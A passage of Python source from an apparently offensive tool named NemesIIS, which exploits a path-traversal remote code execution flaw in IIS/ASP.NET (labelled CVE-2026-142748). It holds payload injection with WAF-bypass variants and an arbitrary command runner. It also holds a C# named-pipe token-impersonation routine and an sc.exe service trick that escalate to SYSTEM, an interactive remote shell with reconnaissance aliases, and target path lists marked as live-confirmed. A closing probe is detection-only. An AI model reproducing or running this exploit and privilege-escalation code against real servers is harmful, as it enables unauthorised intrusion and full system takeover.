                  comp_list: list | None = None,
                  waf_bypass: bool = False,
                  arch: str = "all",
                  mode: str = "header",
                  proxy: str | None = None,
                  lang: str = "auto") -> dict:
    """
    Confirm RCE via header marker injection.
    lang: 'vb' (VB.NET only), 'cs' (C# only), 'auto' (VB first, CS if 500s).

    Returns dict: exploited, comp, page, waf_style, marker, path, error, lang.
    """
    result = dict(exploited=False, comp=None, waf_style=None,
                  marker=None, path=None, error=None, lang=None)

    if comp_list is None:
        entries = list(_WINSXS_PRIORITY) + list(_WINSXS_EXTENDED)
    else:
        entries = comp_list

    if arch != "all":
        entries = [(c, pg, lb) for c, pg, lb in entries if c.startswith(arch + "_")]

    styles = _WAF_STYLES if waf_bypass else ["plain"]

    # Phase 1 — VB.NET payload
    cs_candidates: list = []  # (comp, page, waf_style) that returned 500

    if lang in ("vb", "auto"):
        for comp, page, _label in entries:
            for waf_style in styles:
                uniq   = "".join(random.choices(string.ascii_letters, k=6))
                marker = "".join(random.choices(string.ascii_lowercase, k=10))
                if mode == "header":
                    path = _payload_header(marker, comp, uniq, waf_style, page)
                    sc, hdrs, body = _send_exploit(url, path, timeout, proxy=proxy)
                    if sc == 200 and hdrs.get("x-marker") == marker:
                        result.update(exploited=True, comp=comp, page=page,
                                      waf_style=waf_style, marker=marker,
                                      path=path, lang="vb")
                        return result
                    if sc == 500 and lang == "auto":
                        cs_candidates.append((comp, page, waf_style))
                else:
                    path = _payload_cmd("whoami", comp, uniq, False, waf_style, page)
                    sc, hdrs, body = _send_exploit(url, path, timeout, proxy=proxy)
                    body_clean = body.strip().lower()
                    if (sc == 200 and body.strip()
                            and not body_clean.startswith(
                                ("<!doctype", "<html", "<head", "<?xml", "<error", "<!-"))):
                        result.update(exploited=True, comp=comp, page=page,
                                      waf_style=waf_style, marker=body.strip()[:60],
                                      path=path, lang="vb")
                        return result
                    if sc == 500 and lang == "auto":
                        cs_candidates.append((comp, page, waf_style))

    # Phase 2 — C# payload
    # lang="cs": try all entries; lang="auto": retry only 500 candidates
    if lang == "cs":
        cs_candidates = [(c, pg, s) for c, pg, _lb in entries for s in styles]

    if cs_candidates:
        for comp, page, waf_style in cs_candidates:
            for prefix in _CS_PREFIXES:
                uniq   = "".join(random.choices(string.ascii_letters, k=6))
                marker = "".join(random.choices(string.ascii_lowercase, k=10))
                path = _payload_header_cs(marker, comp, uniq, waf_style, page, prefix)
                sc, hdrs, body = _send_exploit(url, path, timeout, proxy=proxy)
                if sc == 200 and hdrs.get("x-marker") == marker:
                    result.update(exploited=True, comp=comp, page=page,
                                  waf_style=waf_style, marker=marker,
                                  path=path, lang="cs")
                    return result

    return result


def run_cmd(url: str, cmd: str, timeout: int,
            comp: str, waf_style: str = "plain",
            page: str = "default.aspx",
            proxy: str | None = None,
            lang: str = "vb") -> str:
    """Execute a single command on a confirmed-vulnerable target. Returns output."""
    uniq = "".join(random.choices(string.ascii_letters, k=6))
    if lang == "cs":
        path  = _payload_cmd_cs(cmd, comp, uniq, waf_style, page)
        extra = []
    else:
        use_header = "/" in cmd or len(cmd) > 100 or cmd.lower().startswith("powershell")
        path  = _payload_cmd(cmd, comp, uniq, use_header, waf_style, page)
        extra = [f"X-Cmd: {cmd}"] if use_header else []
    _sc, _hdrs, body = _send_exploit(url, path, timeout,
                                     extra_headers=extra, proxy=proxy)
    return body.strip() or "(no output)"


# ─── Privilege escalation to NT AUTHORITY\SYSTEM ─────────────────────────────

_PRIVESC_PIPE_CS = r'''
$pipeName = "nemesiis_" + [guid]::NewGuid().ToString("N").Substring(0,8)
$cs = @"
using System;
using System.IO;
using System.IO.Pipes;
using System.Runtime.InteropServices;
using System.Diagnostics;
using System.Threading;
using System.Text;

public class NemPE {
    [DllImport("advapi32.dll", SetLastError=true)]
    static extern bool ImpersonateNamedPipeClient(IntPtr h);
    [DllImport("advapi32.dll", SetLastError=true)]
    static extern bool OpenThreadToken(IntPtr t, uint a, bool o, out IntPtr tk);
    [DllImport("advapi32.dll", SetLastError=true)]
    static extern bool DuplicateTokenEx(IntPtr e, uint a, IntPtr ta, int il, int tt, out IntPtr n);
    [DllImport("kernel32.dll")] static extern IntPtr GetCurrentThread();
    [DllImport("advapi32.dll", SetLastError=true)]
    static extern bool RevertToSelf();
    [DllImport("advapi32.dll", SetLastError=true, CharSet=CharSet.Auto)]
    static extern bool CreateProcessAsUser(IntPtr hToken, string lpApp, string lpCmd,
        IntPtr lpPA, IntPtr lpTA, bool bInherit, uint dwFlags, IntPtr lpEnv,
        string lpDir, ref STARTUPINFO si, out PROCESS_INFORMATION pi);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern bool CloseHandle(IntPtr h);
    [DllImport("kernel32.dll")]
    static extern bool GetExitCodeProcess(IntPtr h, out uint code);

    [StructLayout(LayoutKind.Sequential, CharSet=CharSet.Auto)]
    public struct STARTUPINFO {
        public int cb; public string lpReserved, lpDesktop, lpTitle;
        public int dwX, dwY, dwXSize, dwYSize, dwXCntChrs, dwYCntChrs;
        public int dwFillAttr, dwFlags; public short wShowWindow, cbReserved2;
        public IntPtr lpReserved2, hStdInput, hStdOutput, hStdError;
    }
    [StructLayout(LayoutKind.Sequential)]
    public struct PROCESS_INFORMATION {
        public IntPtr hProcess, hThread;
        public int dwProcessId, dwThreadId;
    }

    public static string Run(string pipeName, string command) {
        // Step 1: get a SYSTEM token via named pipe from a SYSTEM service trigger
        string outFile = System.IO.Path.GetTempPath() + "nem_" + pipeName + ".txt";
        string wrappedCmd = "cmd.exe /c " + command + " > "" + outFile + "" 2>&1";

        // Fall back: use sc.exe to run as LocalSystem and read output file
        string svcName = "Nem" + pipeName.Substring(8, 4);
        try {
            RunSc(svcName, wrappedCmd);
            System.Threading.Thread.Sleep(4000);
            if (System.IO.File.Exists(outFile)) {
                string r = System.IO.File.ReadAllText(outFile);
                try { System.IO.File.Delete(outFile); } catch {}
                return r;
            }
        } catch {}

        // If sc failed try pipe impersonation with CreateProcessAsUser
        var pipe = new NamedPipeServerStream(pipeName, PipeDirection.InOut, 1,
            PipeTransmissionMode.Message, PipeOptions.None);
        var t = new System.Threading.Thread(() => {
            System.Threading.Thread.Sleep(300);
            try {
                var c = new NamedPipeClientStream(".", pipeName, PipeDirection.InOut);
                c.Connect(3000); c.Close();
            } catch {}
        });
        t.Start();
        pipe.WaitForConnection();
        ImpersonateNamedPipeClient(pipe.SafePipeHandle.DangerousGetHandle());
        IntPtr tok = IntPtr.Zero, dup = IntPtr.Zero;
        OpenThreadToken(GetCurrentThread(), 0x0002|0x0008, false, out tok);
        DuplicateTokenEx(tok, 0x10000000, IntPtr.Zero, 2, 1, out dup);
        RevertToSelf();
        pipe.Close();
        if (dup == IntPtr.Zero) return "(escalation failed — no SYSTEM token)";
        STARTUPINFO si = new STARTUPINFO { cb = Marshal.SizeOf(typeof(STARTUPINFO)) };
        PROCESS_INFORMATION pi;
        bool ok = CreateProcessAsUser(dup, null, wrappedCmd, IntPtr.Zero, IntPtr.Zero,
            false, 0x08000000, IntPtr.Zero, null, ref si, out pi);
        if (!ok) return "(CreateProcessAsUser failed: " + Marshal.GetLastWin32Error() + ")";
        var ph = System.Diagnostics.Process.GetProcessById(pi.dwProcessId);
        ph.WaitForExit(10000);
        CloseHandle(pi.hProcess); CloseHandle(pi.hThread); CloseHandle(dup);
        if (System.IO.File.Exists(outFile)) {
            string r = System.IO.File.ReadAllText(outFile);
            try { System.IO.File.Delete(outFile); } catch {}
            return r;
        }
        return "(no output)";
    }

    static void RunSc(string svc, string cmd) {
        string bat = System.IO.Path.GetTempPath() + svc + ".bat";
        System.IO.File.WriteAllText(bat, "@echo off
" + cmd + "
");
        var p = System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo(
            "sc.exe", "create " + svc + " binPath= \"cmd.exe /c " + bat + "\" " +
            "type= own start= demand obj= LocalSystem") {
            UseShellExecute=false, CreateNoWindow=true });
        p.WaitForExit(5000);
        var p2 = System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo(
            "sc.exe", "start " + svc) { UseShellExecute=false, CreateNoWindow=true });
        p2.WaitForExit(5000);
        System.Threading.Thread.Sleep(2000);
        var p3 = System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo(
            "sc.exe", "delete " + svc) { UseShellExecute=false, CreateNoWindow=true });
        p3.WaitForExit(3000);
        try { System.IO.File.Delete(bat); } catch {}
    }
}
"@
Add-Type -TypeDefinition $cs -Language CSharp
[NemPE]::Run($pipeName, "__CMD__")
'''

_PRIVESC_SC_TEMPLATE = (
    'sc.exe create NemTmp binPath= "cmd.exe /c __CMD__ > C:\\Windows\\Temp\\nem_out.txt 2>&1" '
    'type= own start= demand obj= LocalSystem & '
    'sc.exe start NemTmp & '
    'ping -n 3 127.0.0.1 > nul & '
    'type C:\\Windows\\Temp\\nem_out.txt & '
    'sc.exe delete NemTmp & '
    'del /f C:\\Windows\\Temp\\nem_out.txt'
)


def privesc_check(url: str, timeout: int,
                  comp: str, waf_style: str = "plain",
                  page: str = "default.aspx",
                  proxy: str | None = None,
                  lang: str = "vb") -> dict:
    """Check current user and available privileges for SYSTEM escalation."""
    result = {"current_user": "", "privileges": [], "can_escalate": False,
              "method": "none", "error": None}

    whoami = run_cmd(url, "whoami", timeout, comp, waf_style, page, proxy, lang)
    if not whoami or whoami == "(no output)":
        result["error"] = "Failed to run whoami"
        return result
    result["current_user"] = whoami.strip().lower()

    if "nt authority\\system" in result["current_user"]:
        result["can_escalate"] = True
        result["method"] = "already_system"
        return result

    privs = run_cmd(url, "whoami /priv", timeout, comp, waf_style, page, proxy, lang)
    if privs and privs != "(no output)":
        priv_lines = privs.strip().split("\n")
        enabled_privs = []
        for line in priv_lines:
            low = line.lower()
            if "enabled" in low and "disabled" not in low:
                parts = line.split()
                if parts:
                    enabled_privs.append(parts[0])
        result["privileges"] = enabled_privs

        if any("seimpersonateprivilege" in p.lower() for p in enabled_privs):
            result["can_escalate"] = True
            result["method"] = "impersonate"
        elif any("seassignprimarytokenprivilege" in p.lower() for p in enabled_privs):
            result["can_escalate"] = True
            result["method"] = "assign_token"
        elif any("sedebugprivilege" in p.lower() for p in enabled_privs):
            result["can_escalate"] = True
            result["method"] = "debug"

    return result


def escalate_to_system(url: str, cmd: str, timeout: int,
                       comp: str, waf_style: str = "plain",
                       page: str = "default.aspx",
                       proxy: str | None = None,
                       lang: str = "vb",
                       method: str = "impersonate") -> dict:
    """Execute a command as NT AUTHORITY\\SYSTEM via the detected escalation method."""
    result = {"success": False, "output": "", "method_used": method, "error": None}

    if method == "already_system":
        output = run_cmd(url, cmd, timeout, comp, waf_style, page, proxy, lang)
        result["success"] = True
        result["output"] = output
        return result

    if method in ("impersonate", "assign_token", "debug"):
        ps_script = _PRIVESC_PIPE_CS.replace("__CMD__", cmd.replace('"', '`"'))
        ps_oneliner = ps_script.replace("\n", " ").strip()
        ps_cmd = f'powershell -NoProfile -NonInteractive -Command "{ps_oneliner}"'
        output = run_cmd(url, ps_cmd, timeout + 10, comp, waf_style, page, proxy, lang)
        if output and output != "(no output)":
            result["success"] = True
            result["output"] = output
            return result

    sc_cmd = _PRIVESC_SC_TEMPLATE.replace("__CMD__", cmd.replace('"', '\\"'))
    output = run_cmd(url, sc_cmd, timeout + 10, comp, waf_style, page, proxy, lang)
    if output and output != "(no output)":
        result["success"] = True
        result["output"] = output
        result["method_used"] = "sc_service"
        return result

    result["error"] = "All escalation methods failed"
    return result


def interactive_shell(url: str, timeout: int,
                      comp: str, waf_style: str = "plain",
                      page: str = "default.aspx",
                      proxy: str | None = None,
                      lang: str = "vb",
                      system_mode: bool = False,
                      system_method: str = "impersonate") -> None:
    """Interactive command shell against a confirmed-vulnerable IIS target."""
    hostname  = url.split("//")[-1].split("/")[0].split(".")[0][:14]
    aliases   = {
        # Recon shortcuts
        "sysinfo" : "systeminfo",
        "users"   : "net user",
        "procs"   : "tasklist /v",
        "netcons" : "netstat -ano",
        "privs"   : "whoami /priv",
        "groups"  : "whoami /groups",
        # Unix-style filesystem aliases
        "ls"      : "dir",
        "pwd"     : "cd",
        "cat"     : "type",
        "ps"      : "tasklist",
        "ifconfig": "ipconfig /all",
        "env"     : "set",
        "clear"   : "cls",
    }
    _MODES     = {"!cmd": "cmd", "!ps": "powershell", "!raw": "raw"}
    shell_mode = "cmd"   # default: route all commands through cmd /c

    sys_label = f"{RED}SYSTEM{RESET}" if system_mode else "user"

    def _print_header():
        print(f"\n{BOLD}{CYAN}╔{'═' * 56}╗")
        print(f"║  NemesIIS Shell — {url[:36]:<36}║")
        print(f"║  Component : {comp[:42]:<42}║")
        print(f"║  WAF style : {waf_style:<42}║")
        print(f"║  Lang      : {lang:<42}║")
        print(f"║  Shell mode: {shell_mode:<42}║")
        if system_mode:
            priv_str = f"SYSTEM ({system_method})"
            print(f"║  Privilege : {priv_str:<42}║")
        print(f"╠{'═' * 56}╣")
        print(f"║  !cmd / !ps / !raw  to switch shell mode        ║")
        print(f"║  'help' for aliases  |  'exit' to quit          ║")
        print(f"╚{'═' * 56}╝{RESET}\n")

    _print_header()

    while True:
        try:
            priv_tag = f"{RED}SYSTEM{RESET}" if system_mode else shell_mode
            prompt = (f"{BOLD}{CYAN}nemes"
                      f"{DIM}[{priv_tag}|{shell_mode}]{RESET}"
                      f"{BOLD}{CYAN}@{hostname}>{RESET} ")
            raw = input(prompt).strip()
        except (EOFError, KeyboardInterrupt):
            print()
            break
        if not raw:
            continue
        if raw.lower() in ("exit", "quit", "q"):
            break
        if raw.lower() == "help":
            print(f"  Mode     : {shell_mode}  (!cmd / !ps / !raw to switch)")
            print(f"  SYSTEM   : {'ON' if system_mode else 'OFF'}")
            print(f"  Aliases  : {', '.join(sorted(aliases.keys()))}")
            print(f"  cmd mode : every command wrapped in  cmd /c <cmd>  (all built-ins work)")
            print(f"  ps  mode : every command wrapped in  powershell -NoProfile -NonInteractive -Command <cmd>")
            print(f"  raw mode : command sent as-is  (original behaviour, no wrapping)")
            continue
        if raw.lower() in _MODES:
            shell_mode = _MODES[raw.lower()]
            print(f"  {DIM}[shell mode → {shell_mode}]{RESET}")
            continue
        cmd = aliases.get(raw.lower(), raw)
        if shell_mode == "cmd" and not cmd.lower().startswith("cmd "):
            cmd = f"cmd /c {cmd}"
        elif shell_mode == "powershell" and not cmd.lower().startswith("powershell"):
            cmd = f"powershell -NoProfile -NonInteractive -Command {cmd}"
        if system_mode:
            er = escalate_to_system(url, cmd, timeout, comp, waf_style, page,
                                    proxy, lang, system_method)
            output = er["output"] if er["success"] else run_cmd(
                url, cmd, timeout, comp, waf_style, page, proxy, lang)
        else:
            output = run_cmd(url, cmd, timeout, comp, waf_style, page, proxy, lang)
        for line in output.split("\n"):
            print(f"  {line}")
        print()


# ─── WinSxS traversal probe ──────────────────────────────────────────────────
# Component list sourced from:
#   - NemesIIS-CVE-2026-142748 winsxs.txt (live/local/writeup/gh confirmed)
#   - dinosn/CVE-2026-142748 poc.py path list (msil / RAM components)
#
# Probe uses the EXACT path structure of the CVE-2026-142748 PoC WITHOUT
# any VB.NET/C# payload injection:
#   /(X(A))/<benign_padding>/...×8/Windows/WinSxS/<comp>/<page>
#
# Dec 8 2026 patch adds IIS-level validation: bare HTTP 400 for this pattern.
# Unpatched IIS passes to ASP.NET → 200/500 (component found) or 404 (absent).
#
# Entries tagged "live" were confirmed to hit real targets.
# Entries tagged "poc 介质" are from MS install media, not yet live-confirmed.
_WINSXS_DOTS = 8   # "..." traversal depth — must reach C:\ from any webroot

# Priority A: live/local/writeup confirmed — tried first, early-exit on hit
_WINSXS_PRIORITY = [
    # (component, page, label)
    # .NET 4.x WebAdmin — most common, Windows 10/11/Server all versions
    ("x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
     "default.aspx", "netfx4 x86 4.15806 [live×3]"),
    ("amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",
     "default.aspx", "netfx4 amd64 4.15806 [local]"),
    ("x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",
     "default.aspx", "netfx4 x86 4.15840 [local]"),
    ("amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",
     "default.aspx", "netfx4 amd64 4.15840 [local]"),
    ("x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
     "default.aspx", "netfx4 x86 4.15920 [writeup]"),
    ("amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75",
     "default.aspx", "netfx4 amd64 4.15920 [poc介质]"),
    # WinServer 2019/2016/2025 in-box .NET (poc.py VM confirmed)
    ("x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",
     "default.aspx", "netfx4 x86 4.15713 [pocVM Srv2019 4.7.2]"),
    ("amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2",
     "default.aspx", "netfx4 amd64 4.15713 [pocVM Srv2019 4.7.2]"),
    ("x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22",
     "default.aspx", "netfx4 x86 4.14305 [pocVM Srv2016 4.6.2]"),
    ("amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_b50de10ff887351c",
     "default.aspx", "netfx4 amd64 4.14305 [pocVM Srv2016 4.6.2]"),
    ("x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3",
     "default.aspx", "netfx4 x86 4.15912 [pocVM Srv2025 4.8.1]"),
    ("amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a412720117039d",
     "default.aspx", "netfx4 amd64 4.15912 [pocVM Srv2025 4.8.1]"),
    # .NET 2.0/3.5 (Server 2019/2016/2012R2)
    ("x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_a0c3511bd585129a",
     "default.aspx", "netfx x86 10.19041 Srv2019 [local]"),
    ("amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_59161a44c108e994",
     "default.aspx", "netfx amd64 10.19041 Srv2019 [local]"),
    ("x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_96dbb48be4b4810e",
     "default.aspx", "netfx x86 10.14393 Srv2016 [forum]"),
    ("amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_4f2e7db4d0385808",
     "default.aspx", "netfx amd64 10.14393 Srv2016 [forum]"),
    ("x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_6.3.9600.16384_none_fae7ec4908907629",
     "default.aspx", "netfx x86 6.3.9600 Srv2012R2 [forum]"),
    # Win7/.NET4 (forum confirmed)
    ("x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",
     "default.aspx", "netfx4 x86 4.9696 Win7 [forum]"),
    ("amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a",
     "default.aspx", "netfx4 amd64 4.9696 Win7 [forum]"),
    # RD Web Access / PowerShell Web Access logon.aspx (dinosn poc.py confirmed live)
    ("msil_microsoft-windows-p..ccess-web.resources_31bf3856ad364e35_10.0.17763.1_en-us_2af6e2a5d0b64d6c",
     "logon.aspx", "RDWeb logon Srv2016 [live RCE confirmed]"),
    ("msil_microsoft-windows-p..ccess-web.resources_31bf3856ad364e35_10.0.20348.1_en-us_c39ff644419377e9",
     "logon.aspx", "RDWeb logon Srv2022"),
    ("msil_microsoft-windows-p..ccess-web.resources_31bf3856ad364e35_10.0.14393.0_en-us_67a5643b8f3f85d7",
     "logon.aspx", "RDWeb logon Srv2016RTM"),
    ("msil_microsoft-windows-p..ccess-web.resources_31bf3856ad364e35_6.3.9600.16384_en-us_2aef58cb4c83e7e4",
     "logon.aspx", "RDWeb logon Srv2012R2"),
    ("amd64_ram-site-accountpage_31bf3856ad364e35_6.3.9600.16384_none_be2fc30a9a4fef1e",
     "Logon.aspx", "RAM account Srv2012R2"),
    ("arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d71a83f25cbb9",
     "default.aspx", "netfx4 arm64 4.15920 Win11"),
]

# Priority B: offline install media entries — tried only if priority A all miss
_WINSXS_EXTENDED = [
    ("x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",   "default.aspx", "x86 4.15744 4.8"),
    ("x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.551_none_e43af837be6f8353",   "default.aspx", "x86 4.15744.551 4.8"),
    ("x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb", "default.aspx", "x86 4.15552 4.7.2"),
    ("x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90", "default.aspx", "x86 4.14928 4.7.1"),
    ("x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f", "default.aspx", "x86 4.14320 4.7"),
    ("x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6", "default.aspx", "x86 4.10608 4.6.2"),
    ("amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_9c8db9a4a9f36602", "default.aspx", "amd64 4.15744 4.8"),
    ("amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_145a37d52c8d6cc5","default.aspx", "amd64 4.15552 4.7.2"),
    ("amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_0d13972d879bc28a","default.aspx", "amd64 4.14928 4.7.1"),
    ("amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_6ce2ccfb28865649","default.aspx", "amd64 4.14320 4.7"),
    ("amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_1eac954140ba2ec0","default.aspx", "amd64 4.10608 4.6.2"),
    # Server 2012 R2
    ("x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",   "default.aspx", "x86 4.9680 2012R2 4.7.2"),
    ("x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",   "default.aspx", "x86 4.9664 2012R2 4.7.1"),
    ("x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",   "default.aspx", "x86 4.9648 2012R2 4.7"),
    ("x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3",   "default.aspx", "x86 4.9632 2012R2 4.6.2"),
    ("amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_d9ea727b938d4397", "default.aspx", "amd64 4.9680 2012R2 4.7.2"),
    ("amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_d589038f9a88fb49", "default.aspx", "amd64 4.9664 2012R2 4.7.1"),
    ("amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_d12d0a73a17fad6c", "default.aspx", "amd64 4.9648 2012R2 4.7"),
    ("amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_d01e399fa2734fbd", "default.aspx", "amd64 4.9632 2012R2 4.6.2"),
    # Server 2012
    ("x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc",   "default.aspx", "x86 4.9296 Srv2012"),
    ("x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819",   "default.aspx", "x86 4.9280 Srv2012"),
    ("x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb",   "default.aspx", "x86 4.9264 Srv2012"),
    ("x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee",   "default.aspx", "x86 4.9248 Srv2012"),
    ("x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f",   "default.aspx", "x86 4.9232 Srv2012"),
    ("amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_ba3d967f176c89f6", "default.aspx", "amd64 4.9296 Srv2012"),
    ("amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_b92f3d69185fdf13", "default.aspx", "amd64 4.9280 Srv2012"),
    ("amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_b4cdce7d1f5b96c5", "default.aspx", "amd64 4.9264 Srv2012"),
    ("amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_b071d561265248e8", "default.aspx", "amd64 4.9248 Srv2012"),
    ("amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_af63048d2745eb39", "default.aspx", "amd64 4.9232 Srv2012"),
    # ARM64 (Windows 11 on ARM)
    ("arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a411d0011704e1",   "default.aspx", "arm64 4.15912 Win11"),
    ("arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9ee803f27e02",   "default.aspx", "arm64 4.15840 Win11"),
]


def _load_winsxs_file(path: str) -> list:
    """
    Load WinSxS component names from an external file (NemesIIS-CVE-2026-142748
    winsxs.txt format). Each line is: <component_name> [# comment].
    Returns list of (component, page, label) tuples.
    """
    entries = []
    try:
        with open(path, encoding="utf-8", errors="replace") as fh:
            for raw in fh:
                name = raw.split("#", 1)[0].strip()
                if not name:
                    continue
                # Determine page: msil/ram-site entries use logon.aspx,
                # all netfx4/netfx-aspnet_webadmin use default.aspx
                if "p..ccess-web" in name or "ram-site" in name:
                    page = "logon.aspx" if "p..ccess" in name else "Logon.aspx"
                else:
                    page = "default.aspx"
                entries.append((name, page, f"{name[:40]}... [file]"))
    except OSError:
        pass
    return entries


def _winsxs_path(comp: str, page: str, nonce: str, dots: int = _WINSXS_DOTS) -> str:
    """
    Build WinSxS traversal URL path WITHOUT any payload injection.

    Uses the same /(X(A))/ cookieless-session + "..." traversal structure as
    the CVE-2026-142748 PoC, but with a benign padding segment instead of
    VB.NET code:

      /(X(A))/<padding><nonce>/...×dots/Windows/WinSxS/<comp>/<page>

    Patched IIS (Dec 8 2026 fix): HTTP 400 bare (IIS-level rejection).
    Unpatched IIS: passes request to ASP.NET → 200/500/404.
    """
    # Safe ASCII padding — no VB code, no colon, no U+2028, no special chars.
    # Length chosen so physical path comfortably exceeds 259-char threshold
    # that triggers IsSuspiciousPhysicalPath() weak-check branch.
    segment = "s" * 230 + nonce
    target_rel = f"Windows/WinSxS/{comp}/{page}"
    suffix = "/..." * dots + "/" + target_rel
    return f"/(X(A))/{segment}{suffix}"


def _winsxs_probe(url: str, timeout: int,
                  extra_probes: list | None = None) -> tuple:
    """
    T10: WinSxS traversal path probe — detection-only, NO payload injection.

    Uses the EXACT path structure of CVE-2026-142748 PoC without VB.NET code:
      /(X(A))/<benign_pad>/...×8/Windows/WinSxS/<comp>/<page>

    Two-tier probing (from NemesIIS-CVE-2026-142748 winsxs.txt):
      Priority A (_WINSXS_PRIORITY) — live/local/confirmed entries, tried first.
      Priority B (_WINSXS_EXTENDED) — offline-install-media entries, tried only
                                      if priority A yields no definitive result.
    Custom: pass extra_probes list (from --winsxs-file) to override defaults.

    Returns (status_str, detail_str, evidence_list)
      status_str: "PATCHED"|"ACTIVE"|"WAF_BLOCKED"|"NOT_FOUND"|"CATCHALL"|"UNKNOWN"
    """
    evidence: list = []
    session = _make_session()
    hdr = {"User-Agent": "Mozilla/5.0 (compatible; SecurityAudit/3.0)"}

    def _send_probe(path: str):
        try:
            t0 = time.monotonic()
            rp = session.get(urljoin(url, path), timeout=timeout, verify=False,
                             allow_redirects=False, headers=hdr, stream=True)
            body = b"".join(
                chunk for i, chunk in enumerate(rp.iter_content(512)) if i < 8
            )
            return rp.status_code, body, int((time.monotonic() - t0) * 1000)
        except Exception:
            return None, b"", 0

    # ── Canary: bogus component in traversal format ──────────────────────────
    rand_hex     = "".join(random.choices(string.hexdigits.lower(), k=16))
    rand_comp    = ("amd64_bogus-winsxs-"
                    + "".join(random.choices(string.ascii_lowercase, k=10))
                    + f"_4.0.0.0_none_{rand_hex}")
    canary_nonce = "".join(random.choices(string.hexdigits.lower(), k=8))
    canary_path  = _winsxs_path(rand_comp, "default.aspx", canary_nonce)
    canary_status, canary_body, _ = _send_probe(canary_path)

    if (canary_status == 400
            and len(canary_body) <= 16 and b"Bad Request" in canary_body):
        return (
            "PATCHED",
            "WinSxS traversal canary → HTTP 400 bare (IIS-level rejection — patch confirmed)",
            ["T10 WinSxS traversal canary → HTTP 400 bare — Dec 8 2026 patch confirmed"],
        )

    # ── Build probe list ─────────────────────────────────────────────────────
    # extra_probes (from --winsxs-file) overrides default list entirely
    probe_list_a = extra_probes if extra_probes else list(_WINSXS_PRIORITY)
    probe_list_b = [] if extra_probes else list(_WINSXS_EXTENDED)

    patched_hits  = 0
    active_hits   = 0
